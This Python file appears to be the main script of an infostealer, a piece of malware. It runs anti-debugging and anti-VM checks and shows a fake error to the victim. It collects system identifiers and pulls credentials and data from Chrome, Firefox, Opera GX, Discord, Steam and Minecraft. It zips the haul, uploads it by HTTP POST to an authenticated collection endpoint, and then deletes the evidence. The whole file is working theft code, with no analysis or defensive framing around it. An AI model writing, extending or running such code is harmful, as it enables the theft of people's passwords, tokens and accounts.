from utils import SmartThread, ENCODING, systemData, Fakerror, AntiDebug, AntiVM, USER
from Discord import Discord
from Browsers import FireFox, OperaGX, Chrome
from Steam import Steam
from Minecraft import Minecraft
from random import choice
from string import ascii_uppercase
import os, shutil
from zipfile import ZipFile
from requests import post
from json import dump


ownerLogin = "penis"
mainfolders = ['C:/tmp', 'C:/Temp', f'C:/Users/{USER}/.cache']
tmpfolder = choice(mainfolders)
MAINFOLDER = os.path.join(tmpfolder, choice(ascii_uppercase) * 3 + choice(ascii_uppercase) * 5 + choice(ascii_uppercase) * 7)
print(MAINFOLDER)
os.mkdir(MAINFOLDER)
log = open(f"{MAINFOLDER}/357.log", 'w', encoding=ENCODING)
log.write("STARTING STEALER\n\n\n")
log.write("\n\nANTIDEBUG CHECKING\n")
antidebugResult = AntiDebug()
if antidebugResult:
    rrr = '\n\t\t'.join(antidebugResult)
    log.write(f"    AntiDebugResults:{rrr}\n")
else:
    log.write("     AntiDebugResults - CLEAR")
antiVMResult = AntiVM().check()
log.write("\n\nANTIVM CHECKING\n")
if antiVMResult:
    rrr = '\n\t\t'.join(antiVMResult)
    log.write(f"    AntiVMesults:{rrr}\n")
else:
    log.write("     AntiVMResults - CLEAR")
log.write("\n\nGETTING SYSTEMDATA\n")
hwid, mac, ip, motherboard, cpu, language, OS = systemData()
log.write(f'''
    HWID - {hwid}
    MAC ADDRESS - {mac}
    IP ADDRES - {ip}
    MOTHERBOARD - {motherboard}
    CPU - {cpu}
    LANG - {language}
    OS - {OS}''')
with open(f"{MAINFOLDER}/systemInfo.json", 'w') as systemInfo:
    dump({'hwid': hwid, 'mac': mac, 'ip': ip, 'motherboard': motherboard, 'cpu': cpu, 'lang': language, 'os': OS}, systemInfo, indent=4)

def fak():
    if Fakerror():
        log.write("\n\nCREATING FAKE ERROR\n")
        log.write("\tSuccessfully created")
    else:
        log.write("\n\nCREATING FAKE ERROR\n")
        log.write("\tNot created, skipping")
SmartThread(fak).start()

log.write("\n\nSTEALLING DATA\n")
classes = [
Minecraft(MAINFOLDER),
Steam(MAINFOLDER),
FireFox(MAINFOLDER),
OperaGX(MAINFOLDER),
Discord(MAINFOLDER)
]
log.write("\tCreated all folders\n\tInitializing all data")
threads = {}
for class_ in classes:
    t = SmartThread(class_.start)
    threads[class_.__class__.__name__] = t 
    t.start()
    log.write(f"\n\tStarted {class_.__class__.__name__} thread")

log.write("\n\nSAVING DATA")

c = Chrome(MAINFOLDER)
res = c.start()
log.write(f"\n\tStarted {c.__class__.__name__} thread")
if res:
    log.write(f"\n\t{c.__class__.__name__} thread returned {res} logs. Saved to {MAINFOLDER}/{c.__class__.__name__}")
else:
    log.write(f"\n\t{c.__class__.__name__} not found or empty")
for name, thread in threads.items():
    res = thread.join()
    if res:
        log.write(f"\n\t{name} thread returned {res} logs. Saved to {MAINFOLDER}/{name}")
    else:
        log.write(f"\n\t{name} not found or empty")


log.write("\n\nARCHIVING LOGS")
log.write("\n\tSuccessfully archivied")
log.write("\n\nSAVING AND SENDING")
log.close()
with ZipFile(f"{tmpfolder}/log.zip", 'w') as zip_object:
    for folder_name, sub_folders, file_names in os.walk(MAINFOLDER):
        path = (folder_name + '\\').strip().replace(MAINFOLDER, '')
        if ':/' in path: continue
        for filename in file_names:
            file_path = os.path.join(folder_name, filename)
            dstpath = path + os.path.basename(file_path)
            zip_object.write(file_path, dstpath)
    zip_object.close()


with open(f"{tmpfolder}/log.zip", 'rb') as f:
    files = {"file": ('log.zip', f, "multipart/form-data")}
    res = post("http://127.0.0.1:444/log", headers={"auth": ownerLogin}, files=files)


shutil.rmtree(MAINFOLDER, True)
os.remove(tmpfolder + "/log.zip")